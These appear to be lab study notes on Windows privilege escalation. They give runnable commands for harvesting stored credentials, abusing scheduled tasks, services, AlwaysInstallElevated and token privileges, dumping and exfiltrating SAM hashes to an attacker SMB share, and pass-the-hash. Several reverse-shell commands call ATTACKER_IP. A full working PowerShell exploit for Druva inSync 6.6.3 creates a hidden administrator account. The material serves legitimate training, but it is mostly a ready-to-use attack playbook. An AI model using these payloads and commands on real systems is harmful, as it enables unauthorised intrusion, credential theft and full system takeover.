# **1. Introduction to Windows Privilege Escalation**

---

## **🔺 What is Privilege Escalation?**

Privilege escalation involves using **existing access** to a system as **User A** and leveraging vulnerabilities to gain access as **User B**.

While the goal is typically to escalate to **administrative privileges**, there may be situations where we must first escalate to **another unprivileged account** before gaining full control.

---

## **🔍 Common Privilege Escalation Vectors**

Privilege escalation can occur due to several **weaknesses** in a system, including:

- **Misconfigurations** in Windows services or scheduled tasks.
- **Excessive privileges** assigned to a user account.
- **Vulnerable software** running with high privileges.
- **Missing security patches** that can be exploited.

Before diving into specific **privilege escalation techniques**, it's important to understand the different **Windows user account types**.

---

## **👤 Windows User Accounts**

Windows systems have **two main types of users**, categorized based on their **privilege levels**:

|**User Type**|**Description**|
|---|---|
|**Administrators**|Users with full **system control**. Can modify configurations and access any file.|
|**Standard Users**|Users with **limited privileges**, restricted to personal files and non-administrative tasks.|

🔹 **Users with administrative privileges** are part of the **Administrators group**.  
🔹 **Standard users** belong to the **Users group** and have restricted access.

---

## **🔑 Special Built-In Windows Accounts**

Windows has several **built-in accounts** that play an important role in system processes:

|**Account**|**Description**|
|---|---|
|**SYSTEM / LocalSystem**|The highest-privilege account, even more powerful than an **Administrator**.|
|**Local Service**|Runs **Windows services** with minimal privileges. Uses **anonymous network connections**.|
|**Network Service**|Runs **Windows services** with minimal privileges but can authenticate to the network using **computer credentials**.|

These accounts **cannot be accessed like normal user accounts**, but **exploiting misconfigurations** in certain services can grant **their privileges**.

---

## **🛠️ Summary Table**

|**Concept**|**Description**|
|---|---|
|**Privilege Escalation**|Gaining **higher privileges** by exploiting system weaknesses.|
|**Admin vs Standard Users**|Administrators have **full control**, while standard users are **restricted**.|
|**SYSTEM Account**|**Highest privilege account** in Windows, more powerful than Admin.|
|**Local & Network Service**|**Low-privilege accounts** used to run Windows services.|

🔹 **Understanding user accounts is crucial** before attempting privilege escalation techniques.

---
# **2. Credential Harvesting for Privilege Escalation**

---

## **🔑 Extracting Credentials from Stored Locations**

Windows systems often **store user credentials** in various locations, which can be exploited to escalate privileges.  
Attackers can extract **passwords from configuration files, command history, saved credentials, and software registry keys**.

---

## **🔍 Extracting Credentials from PowerShell History**

Whenever a user runs a **PowerShell command**, it gets stored in a history file.  
If a **password was entered directly in a command**, it can be retrieved using:

```cmd
type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
```

🔹 This **only works in cmd.exe**.  
🔹 In **PowerShell**, use:

```powershell
type $Env:userprofile\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
```

---

## **🔍 Extracting Saved Windows Credentials**

Windows allows users to **store credentials** for authentication.  
These saved credentials can be listed using:

```cmd
cmdkey /list
```

While **actual passwords** are not visible, credentials can still be used with the `runas` command:

```cmd
runas /savecred /user:admin cmd.exe
```

This allows execution of **commands as another user** without needing their password.

---

## **🔍 Extracting Credentials from IIS Configuration**

Windows' **Internet Information Services (IIS)** stores **web application credentials** in a configuration file called `web.config`.  
Common locations for `web.config`:

```
C:\inetpub\wwwroot\web.config
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
```

To extract **database connection strings**, use:

```cmd
type C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config | findstr connectionString
```

🔹 This can reveal **database credentials** stored in plaintext.

---

## **🔍 Retrieving Credentials from PuTTY**

PuTTY, a popular **SSH client**, stores **proxy authentication credentials** in the Windows registry.  
To retrieve **stored credentials**, run:

```cmd
reg query HKEY_CURRENT_USER\Software\SimonTatham\PuTTY\Sessions\ /f "Proxy" /s
```

🔹 The **ProxyPassword** entry may contain **cleartext credentials**.

---

## **🛠️ Summary Table**

|**Credential Source**|**Command**|**Purpose**|
|---|---|---|
|**PowerShell History**|`type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt`|Extract passwords from **command history**.|
|**Saved Windows Credentials**|`cmdkey /list`|List **stored user credentials**.|
|**Use Saved Credentials**|`runas /savecred /user:admin cmd.exe`|Run commands **as another user**.|
|**IIS Config (web.config)**|`type C:\inetpub\wwwroot\web.config`|Extract **database passwords**.|
|**PuTTY Credentials**|`reg query HKEY_CURRENT_USER\Software\SimonTatham\PuTTY\Sessions\ /f "Proxy" /s`|Retrieve **stored proxy credentials**.|

🔹 **Credential harvesting is one of the easiest ways to escalate privileges**—always check for **stored passwords** before attempting more complex exploits.

---
# **3. Privilege Escalation via Misconfigured Windows Services**

---

## **🔺 Exploiting Scheduled Tasks**

Scheduled tasks are **automated system processes** that can run **scripts or binaries** at specific times.  
If a **task runs as a privileged user** and executes a **user-modifiable script**, it can be exploited for **privilege escalation**.

### **🔍 Identifying Vulnerable Scheduled Tasks**

List all scheduled tasks:

```cmd
schtasks
```

Retrieve details of a specific task:

```cmd
schtasks /query /tn vulntask /fo list /v
```

Example output:

```
Task To Run: C:\tasks\schtask.bat  
Run As User: taskusr1  
```

- **Task To Run**: The script or binary executed by the scheduled task.
- **Run As User**: The user account that executes the task.

If the **task runs as an admin** and **our user can modify the script**, we can **replace it with a malicious payload**.

### **📌 Step 1: Check File Permissions**

```cmd
icacls C:\tasks\schtask.bat
```

Example output:

```
BUILTIN\Users:(I)(F)  
```

Since **Users have Full Control (F)**, we can modify the file.

### **📌 Step 2: Inject a Reverse Shell**

```cmd
echo c:\tools\nc64.exe -e cmd.exe ATTACKER_IP 4444 > C:\tasks\schtask.bat
```

### **📌 Step 3: Start a Netcat Listener**

```bash
nc -lvp 4444
```

### **📌 Step 4: Manually Run the Task (If Allowed)**

```cmd
schtasks /run /tn vulntask
```

If successful, this grants a **reverse shell** with **taskusr1 privileges**.

---

## **🔑 Exploiting AlwaysInstallElevated**

Windows **MSI installer files** can be configured to run **with elevated privileges**, even from an **unprivileged user**.

### **📌 Step 1: Check Registry Settings**

```cmd
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer
```

If both values are set to `1`, **AlwaysInstallElevated is enabled**.

### **📌 Step 2: Generate a Malicious MSI File**

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f msi -o malicious.msi
```

### **📌 Step 3: Start a Metasploit Handler**

```bash
use exploit/multi/handler
set payload windows/x64/shell_reverse_tcp
set LHOST ATTACKER_IP
set LPORT 4444
run
```

### **📌 Step 4: Execute the Malicious Installer**

```cmd
msiexec /quiet /qn /i C:\Windows\Temp\malicious.msi
```

If successful, this grants a **reverse shell with SYSTEM privileges**.

---

## **🛠️ Summary Table**

|**Privilege Escalation Vector**|**Command/Technique**|**Purpose**|
|---|---|---|
|**List scheduled tasks**|`schtasks`|Identify **tasks running with elevated privileges**.|
|**Check task details**|`schtasks /query /tn vulntask /fo list /v`|Find **modifiable scheduled tasks**.|
|**Modify scheduled task script**|`echo c:\tools\nc64.exe -e cmd.exe ATTACKER_IP 4444 > C:\tasks\schtask.bat`|Inject a **reverse shell**.|
|**Check AlwaysInstallElevated**|`reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer`|See if **MSI privilege escalation is possible**.|
|**Generate malicious MSI file**|`msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=PORT -f msi -o malicious.msi`|Create **malicious installer**.|
|**Execute MSI payload**|`msiexec /quiet /qn /i C:\Windows\Temp\malicious.msi`|Gain **SYSTEM privileges**.|

🔹 **Misconfigured scheduled tasks and AlwaysInstallElevated are easy privilege escalation vectors**—always check for them when escalating privileges on Windows.

---
# **4. Privilege Escalation via Windows Service Misconfigurations**

---

## **🔺 Understanding Windows Services**

Windows services are managed by the **Service Control Manager (SCM)**, which starts, stops, and manages system services.

Each service:

- Has an **executable** associated with it.
- Runs **under a specific user account** (e.g., SYSTEM, Local Service, or a standard user).
- Has **Discretionary Access Control Lists (DACLs)** that define **who can modify or start the service**.

---

## **🛠️ Exploiting Insecure Service Executable Permissions**

If a **service executable** has **weak file permissions**, an attacker can replace it with a **malicious payload** that runs with the service’s privileges.

### **📌 Step 1: Identify Service Configuration**

Use `sc qc` to check the service details:

```cmd
sc qc WindowsScheduler
```

Example output:

```
BINARY_PATH_NAME   : C:\PROGRA~2\SYSTEM~1\WService.exe  
SERVICE_START_NAME : .\svcuser1  
```

🔹 The service runs **WService.exe** as **svcuser1**.

### **📌 Step 2: Check Executable Permissions**

```cmd
icacls C:\PROGRA~2\SYSTEM~1\WService.exe
```

Example output:

```
Everyone:(I)(M)  
BUILTIN\Administrators:(I)(F)  
```

🔹 **"Everyone:(M)"** means all users can **modify the file**.

### **📌 Step 3: Replace the Service Executable**

1. **Generate a Reverse Shell Payload**:
    
    ```bash
    msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4445 -f exe-service -o rev-svc.exe
    ```
    
2. **Transfer Payload & Replace Service Binary**:
    
    ```cmd
    move WService.exe WService.exe.bkp
    move C:\Users\thm-unpriv\rev-svc.exe WService.exe
    icacls WService.exe /grant Everyone:F
    ```
    

### **📌 Step 4: Restart the Service to Trigger Execution**

```cmd
sc stop WindowsScheduler
sc start WindowsScheduler
```

If successful, this grants a **reverse shell with svcuser1 privileges**.

---

## **🔑 Exploiting Unquoted Service Paths**

If a **service binary path is not quoted**, Windows **mistakenly interprets spaces** and may execute a malicious file instead of the intended binary.

### **📌 Step 1: Identify an Unquoted Service Path**

```cmd
sc qc "disk sorter enterprise"
```

Example output:

```
BINARY_PATH_NAME   : C:\MyPrograms\Disk Sorter Enterprise\bin\disksrs.exe
```

🔹 Windows **tries to execute**:

1. `C:\MyPrograms\Disk.exe`
2. `C:\MyPrograms\Disk Sorter.exe`
3. `C:\MyPrograms\Disk Sorter Enterprise\bin\disksrs.exe`

If `C:\MyPrograms\Disk.exe` exists, **Windows will execute it first**.

### **📌 Step 2: Check Folder Permissions**

```cmd
icacls C:\MyPrograms
```

🔹 If `Users` have **Write (WD) permissions**, we can place a **malicious binary** in `C:\MyPrograms\Disk.exe`.

### **📌 Step 3: Create and Inject a Malicious Executable**

4. **Generate Payload**:
    
    ```bash
    msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4446 -f exe-service -o rev-svc2.exe
    ```
    
5. **Transfer and Move Payload**:
    
    ```cmd
    move C:\Users\thm-unpriv\rev-svc2.exe C:\MyPrograms\Disk.exe
    icacls C:\MyPrograms\Disk.exe /grant Everyone:F
    ```
    

### **📌 Step 4: Restart the Service**

```cmd
sc stop "disk sorter enterprise"
sc start "disk sorter enterprise"
```

If successful, this grants a **reverse shell with svcusr2 privileges**.

---

## **🔧 Exploiting Insecure Service Permissions**

Some services allow **non-administrator users** to **modify service settings**, which can be exploited to **change the executable path**.

### **📌 Step 1: Check Service Permissions**

Use `AccessChk` from **Sysinternals**:

```cmd
C:\tools\AccessChk\accesschk64.exe -qlc thmservice
```

Example output:

```
BUILTIN\Users SERVICE_ALL_ACCESS
```

🔹 The **Users group** has **full access to modify the service**.

### **📌 Step 2: Replace the Service Executable**

6. **Generate a Reverse Shell Payload**:
    
    ```bash
    msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4447 -f exe-service -o rev-svc3.exe
    ```
    
7. **Transfer and Assign Execution Permissions**:
    
    ```cmd
    icacls C:\Users\thm-unpriv\rev-svc3.exe /grant Everyone:F
    ```
    

### **📌 Step 3: Modify the Service to Run the Payload**

```cmd
sc config THMService binPath= "C:\Users\thm-unpriv\rev-svc3.exe" obj= LocalSystem
```

### **📌 Step 4: Restart the Service**

```cmd
sc stop THMService
sc start THMService
```

If successful, this grants a **SYSTEM shell**.

---

## **🛠️ Summary Table**

|**Privilege Escalation Vector**|**Command/Technique**|**Purpose**|
|---|---|---|
|**Check service configuration**|`sc qc <service>`|Identify **service executable & user account**.|
|**Check executable permissions**|`icacls <path>`|Find **modifiable executables**.|
|**Replace service executable**|`move payload.exe service.exe`|Inject **malicious code** into an insecure service.|
|**Restart the service**|`sc stop <service> && sc start <service>`|Trigger execution **of malicious payload**.|
|**Check for unquoted service paths**|`sc qc <service>`|Find **unquoted paths that allow hijacking**.|
|**Modify service path**|`sc config <service> binPath= "C:\payload.exe"`|Redirect execution to **a malicious file**.|

🔹 **Misconfigured Windows services provide multiple privilege escalation vectors**—always check for **weak permissions, unquoted paths, and insecure executables**.

---
# **5. Privilege Escalation via Windows Privileges**

---

## **🔺 Understanding Windows Privileges**

Windows **privileges** grant users the ability to perform **specific system tasks**.  
Some **privileges** allow **full control over system files**, which attackers can **leverage to escalate privileges**.

### **🔍 Checking User Privileges**

To list the privileges assigned to the current user:

```cmd
whoami /priv
```

🔹 A **complete list** of Windows privileges is available on [Priv2Admin](https://github.com/itm4n/Priv2Admin).

---

## **🛠️ Exploiting SeBackup and SeRestore Privileges**

The **SeBackup** and **SeRestore** privileges allow **reading and writing any system file**, bypassing access controls.  
Attackers can **extract password hashes** from registry hives to escalate privileges.

### **📌 Step 1: Backup the SAM and SYSTEM Registry Hives**

```cmd
reg save hklm\system C:\Users\THMBackup\system.hive
reg save hklm\sam C:\Users\THMBackup\sam.hive
```

🔹 These files contain **password hashes** for local accounts.

### **📌 Step 2: Transfer the Files to an Attacker Machine**

1. **Start an SMB server on the attacker machine**:
    
    ```bash
    mkdir share
    python3 /opt/impacket/examples/smbserver.py -smb2support -username THMBackup -password CopyMaster555 public share
    ```
    
2. **Copy the files from the target machine**:
    
    ```cmd
    copy C:\Users\THMBackup\sam.hive \\ATTACKER_IP\public\
    copy C:\Users\THMBackup\system.hive \\ATTACKER_IP\public\
    ```
    

### **📌 Step 3: Extract Password Hashes**

```bash
python3 /opt/impacket/examples/secretsdump.py -sam sam.hive -system system.hive LOCAL
```

Example output:

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:13a04cdcf3f7ec41264e568127c5ca94:::
```

🔹 The **NTLM hash** for the **Administrator account** is extracted.

### **📌 Step 4: Perform a Pass-the-Hash Attack**

```bash
python3 /opt/impacket/examples/psexec.py -hashes aad3b435b51404eeaad3b435b51404ee:13a04cdcf3f7ec41264e568127c5ca94 administrator@10.10.181.91
```

If successful, this grants a **SYSTEM shell**.

---

## **🔑 Exploiting SeTakeOwnership Privilege**

The **SeTakeOwnership** privilege allows a user to **take ownership of any file**.  
Attackers can replace **system binaries** with **malicious payloads** to escalate privileges.

### **📌 Step 1: Take Ownership of Utilman.exe**

```cmd
takeown /f C:\Windows\System32\Utilman.exe
```

### **📌 Step 2: Grant Full Permissions to Modify It**

```cmd
icacls C:\Windows\System32\Utilman.exe /grant THMTakeOwnership:F
```

### **📌 Step 3: Replace Utilman.exe with cmd.exe**

```cmd
copy C:\Windows\System32\cmd.exe C:\Windows\System32\Utilman.exe
```

### **📌 Step 4: Trigger the Exploit**

1. **Lock the Screen**
2. **Click on the "Ease of Access" Button**
3. **A SYSTEM shell will appear**

---

## **🔧 Exploiting SeImpersonate / SeAssignPrimaryToken Privileges**

These privileges allow a process to **impersonate other users**, including SYSTEM.

Attackers can exploit this using **RogueWinRM**, which abuses Windows **BITS service authentication**.

### **📌 Step 1: Upload RogueWinRM to the Target Machine**

```cmd
copy RogueWinRM.exe C:\tools\
```

### **📌 Step 2: Start a Netcat Listener**

```bash
nc -lvp 4442
```

### **📌 Step 3: Run RogueWinRM to Gain SYSTEM Privileges**

```cmd
C:\tools\RogueWinRM\RogueWinRM.exe -p "C:\tools\nc64.exe" -a "-e cmd.exe ATTACKER_IP 4442"
```

After a short delay, the attacker should receive a **SYSTEM shell**.

---

## **🛠️ Summary Table**

|**Privilege Escalation Vector**|**Command/Technique**|**Purpose**|
|---|---|---|
|**Check assigned privileges**|`whoami /priv`|Identify **exploitable privileges**.|
|**Backup SAM & SYSTEM hives**|`reg save hklm\system system.hive`|Extract **password hashes**.|
|**Extract NTLM hashes**|`secretsdump.py -sam sam.hive -system system.hive LOCAL`|Dump **password hashes** from registry.|
|**Pass-the-Hash attack**|`psexec.py -hashes <hash> administrator@<IP>`|Gain **SYSTEM access**.|
|**Take ownership of a file**|`takeown /f <file>`|Gain control over **system binaries**.|
|**Modify permissions**|`icacls <file> /grant <user>:F`|Allow **full modification** of a file.|
|**Replace Utilman.exe**|`copy cmd.exe Utilman.exe`|Spawn **a SYSTEM shell** from login screen.|
|**Execute RogueWinRM exploit**|`RogueWinRM.exe -p "nc64.exe" -a "-e cmd.exe <IP> <port>"`|Gain **SYSTEM access via impersonation**.|

🔹 **Windows privileges can be abused in multiple ways**—always check for **SeBackup, SeRestore, SeTakeOwnership, and SeImpersonate**.

---
# **6. Privilege Escalation via Unpatched Software**

---

## **🔺 Identifying Vulnerable Software**

Software installed on a Windows system may contain **privilege escalation vulnerabilities** if not updated.  
Attackers can exploit these vulnerabilities to **gain SYSTEM or Administrator privileges**.

### **🔍 Listing Installed Software**

Use **WMIC** to list installed software and their versions:

```cmd
wmic product get name,version,vendor
```

🔹 **Not all installed programs appear in WMIC output**—manually check:

- **Desktop shortcuts**
- **Running services**
- **Program directories (`C:\Program Files`, `C:\ProgramData`)**

Once a **software version** is identified, check **exploit databases** such as:

- [Exploit-DB](https://www.exploit-db.com/)
- [Packet Storm](https://packetstormsecurity.com/)
- **Google Search** (e.g., `"Software Name version exploit"`)

---

## **🛠️ Case Study: Exploiting Druva inSync 6.6.3**

The **Druva inSync 6.6.3** software has a known **privilege escalation vulnerability** that allows **arbitrary command execution as SYSTEM**.

### **🔍 Understanding the Vulnerability**

- **Druva inSync** runs an **RPC (Remote Procedure Call) server** on **port 6064**.
- Procedure **#5** allows executing **arbitrary commands** with SYSTEM privileges.
- A **path traversal bug** lets attackers **bypass execution restrictions**.

### **📌 Step 1: Exploiting Druva inSync via PowerShell**

The following **PowerShell exploit** triggers the vulnerability:

```powershell
$ErrorActionPreference = "Stop"

$cmd = "net user pwnd SimplePass123 /add & net localgroup administrators pwnd /add"

$s = New-Object System.Net.Sockets.Socket(
    [System.Net.Sockets.AddressFamily]::InterNetwork,
    [System.Net.Sockets.SocketType]::Stream,
    [System.Net.Sockets.ProtocolType]::Tcp
)
$s.Connect("127.0.0.1", 6064)

$header = [System.Text.Encoding]::UTF8.GetBytes("inSync PHC RPCW[v0002]")
$rpcType = [System.Text.Encoding]::UTF8.GetBytes("$([char]0x0005)`0`0`0")
$command = [System.Text.Encoding]::Unicode.GetBytes("C:\ProgramData\Druva\inSync4\..\..\..\Windows\System32\cmd.exe /c $cmd");
$length = [System.BitConverter]::GetBytes($command.Length);

$s.Send($header)
$s.Send($rpcType)
$s.Send($length)
$s.Send($command)
```

🔹 This **creates an administrator account (`pwnd`) with password `SimplePass123`**.

### **📌 Step 2: Verify the New Administrator Account**

```cmd
net user pwnd
```

Example output:

```
User name                    pwnd
Account active               Yes
Local Group Memberships      *Administrators *Users
```

### **📌 Step 3: Gain Administrator Access**

Run a command prompt **as Administrator**, using the **pwnd** credentials.

Once inside, retrieve the flag:

```cmd
type C:\Users\Administrator\Desktop\flag.txt
```

---

## **🛠️ Summary Table**

|**Privilege Escalation Vector**|**Command/Technique**|**Purpose**|
|---|---|---|
|**List installed software**|`wmic product get name,version,vendor`|Identify **potentially vulnerable software**.|
|**Search for exploits**|`"Software Name version exploit"`|Find **public vulnerabilities**.|
|**Exploit Druva inSync**|`PowerShell exploit`|Gain **SYSTEM privileges via RPC execution**.|
|**Verify new administrator account**|`net user pwnd`|Confirm **privilege escalation success**.|
|**Use new administrator credentials**|`Run cmd.exe as pwnd`|Obtain **Administrator access**.|

🔹 **Unpatched software is a major privilege escalation risk**—always check for **known vulnerabilities in installed applications**.

---
# **7. Automated Privilege Escalation Enumeration Tools**

---

## **🔺 Why Use Automated Tools?**

Manual enumeration techniques are effective, but **automated scripts** can **speed up** the process and **identify overlooked attack vectors**.

🔹 **Important Note:**

- Automated tools **may miss** certain privilege escalation paths.
- Always combine **manual and automated** enumeration.

---

## **🛠️ Common Privilege Escalation Enumeration Tools**

### **📌 1. WinPEAS**

**WinPEAS** is a Windows privilege escalation tool that collects **system information** and identifies **potential privilege escalation vectors**.

#### **🔍 Running WinPEAS on the Target System**

```cmd
winpeas.exe > outputfile.txt
```

🔹 **Redirect output** to a file for easier analysis.  
🔹 Can be downloaded from [GitHub](https://github.com/carlospolop/PEASS-ng).

---

### **📌 2. PrivescCheck**

**PrivescCheck** is a PowerShell script that identifies **common privilege escalation methods**.

#### **🔍 Running PrivescCheck on the Target System**

1. **Bypass Execution Policy**:
    
    ```powershell
    Set-ExecutionPolicy Bypass -Scope Process -Force
    ```
    
2. **Run the Script**:
    
    ```powershell
    . .\PrivescCheck.ps1
    Invoke-PrivescCheck
    ```
    

🔹 Alternative to **WinPEAS**, but runs **entirely in PowerShell**.  
🔹 Can be downloaded from [GitHub](https://github.com/itm4n/PrivescCheck).

---

### **📌 3. WES-NG (Windows Exploit Suggester - Next Generation)**

**WES-NG** analyzes **missing patches** to identify **exploitable vulnerabilities**.  
Unlike **WinPEAS**, it runs on the **attacking machine** rather than the target system.

#### **🔍 Running WES-NG on the Attacker Machine**

1. **Update the database**:
    
    ```bash
    wes.py --update
    ```
    
2. **Extract system information from the target**:
    
    ```cmd
    systeminfo > systeminfo.txt
    ```
    
3. **Run WES-NG with extracted systeminfo**:
    
    ```bash
    wes.py systeminfo.txt
    ```
    

🔹 Can be downloaded from [GitHub](https://github.com/bitsadmin/wesng).

---

### **📌 4. Metasploit Local Exploit Suggester**

If a **Meterpreter shell** is active, **Metasploit** can suggest **possible privilege escalation exploits**.

#### **🔍 Running Local Exploit Suggester**

```bash
use multi/recon/local_exploit_suggester
set session <SESSION_ID>
run
```

🔹 Automatically **detects vulnerabilities** in the target system.  
🔹 Requires **active Meterpreter session**.

---

## **🛠️ Summary Table**

|**Tool**|**Purpose**|**Runs On**|**Execution**|
|---|---|---|---|
|**WinPEAS**|Identify privilege escalation paths|Target system|`winpeas.exe > outputfile.txt`|
|**PrivescCheck**|Find privilege escalation methods (PowerShell)|Target system|`Invoke-PrivescCheck`|
|**WES-NG**|Detect missing patches/exploits|Attacking machine|`wes.py systeminfo.txt`|
|**Metasploit Local Exploit Suggester**|Suggest privilege escalation exploits|Target system (via Meterpreter)|`run`|

🔹 **Automated tools complement manual enumeration**—use them to **speed up** the discovery of privilege escalation vectors.

---
# **8. Additional Resources for Windows Privilege Escalation**

---

## **🔍 Expanding Your Knowledge**

This room has covered several **privilege escalation techniques** on Windows systems.  
To further enhance your understanding, the following resources provide **additional attack vectors, tools, and methodologies**.

---

## **🛠️ Recommended Resources**

### **📌 1. PayloadsAllTheThings - Windows Privilege Escalation**

- A comprehensive **cheat sheet** for privilege escalation techniques.
- Covers **service misconfigurations, unquoted paths, DLL hijacking, and more**.
- [GitHub Link](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Windows%20-%20Privilege%20Escalation)

---

### **📌 2. Priv2Admin - Abusing Windows Privileges**

- A **list of Windows privileges** that can be exploited for **privilege escalation**.
- Covers **SeBackup, SeRestore, SeTakeOwnership, and SeImpersonate**.
- [GitHub Link](https://github.com/itm4n/Priv2Admin)

---

### **📌 3. RogueWinRM Exploit**

- Exploits **SeImpersonatePrivilege** to gain **SYSTEM** access.
- Abuses **Windows Remote Management (WinRM)** authentication mechanisms.
- [GitHub Link](https://github.com/antonioCoco/RogueWinRM)

---

### **📌 4. Potatoes (JuicyPotato, RottenPotato, SweetPotato, PrintSpoofer)**

- **Exploits** Windows **token impersonation vulnerabilities**.
- Allows **low-privilege users** to gain **SYSTEM access**.
- [GitHub Link](https://github.com/ohpe/juicy-potato)

---

### **📌 5. Decoder's Blog - Token Kidnapping**

- **Detailed breakdown** of **Windows access tokens** and **impersonation attacks**.
- Explains **how SYSTEM tokens can be hijacked**.
- [Blog Link](https://decoder.cloud/)

---

### **📌 6. HackTricks - Windows Local Privilege Escalation**

- **Extensive** list of **Windows privilege escalation techniques**.
- Includes **DLL hijacking, registry abuse, service misconfigurations, and more**.
- [HackTricks Link](https://book.hacktricks.xyz/windows/windows-local-privilege-escalation)

---

## **🛠️ Summary Table**

|**Resource**|**Description**|**Link**|
|---|---|---|
|**PayloadsAllTheThings**|Windows **privilege escalation techniques** cheat sheet|[GitHub](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Windows%20-%20Privilege%20Escalation)|
|**Priv2Admin**|Exploitable **Windows privileges** list|[GitHub](https://github.com/itm4n/Priv2Admin)|
|**RogueWinRM**|**WinRM exploit** for SYSTEM access|[GitHub](https://github.com/antonioCoco/RogueWinRM)|
|**Potatoes (JuicyPotato, RottenPotato, SweetPotato)**|**Token impersonation** exploits|[GitHub](https://github.com/ohpe/juicy-potato)|
|**Decoder's Blog**|**Token hijacking** techniques|[Decoder Blog](https://decoder.cloud/)|
|**HackTricks**|**Comprehensive Windows privilege escalation guide**|[HackTricks](https://book.hacktricks.xyz/windows/windows-local-privilege-escalation)|

🔹 These resources provide **in-depth knowledge** and **practical examples** for **advanced privilege escalation techniques**.

---

This concludes the **Windows Privilege Escalation** module—continue exploring and practicing! 🚀

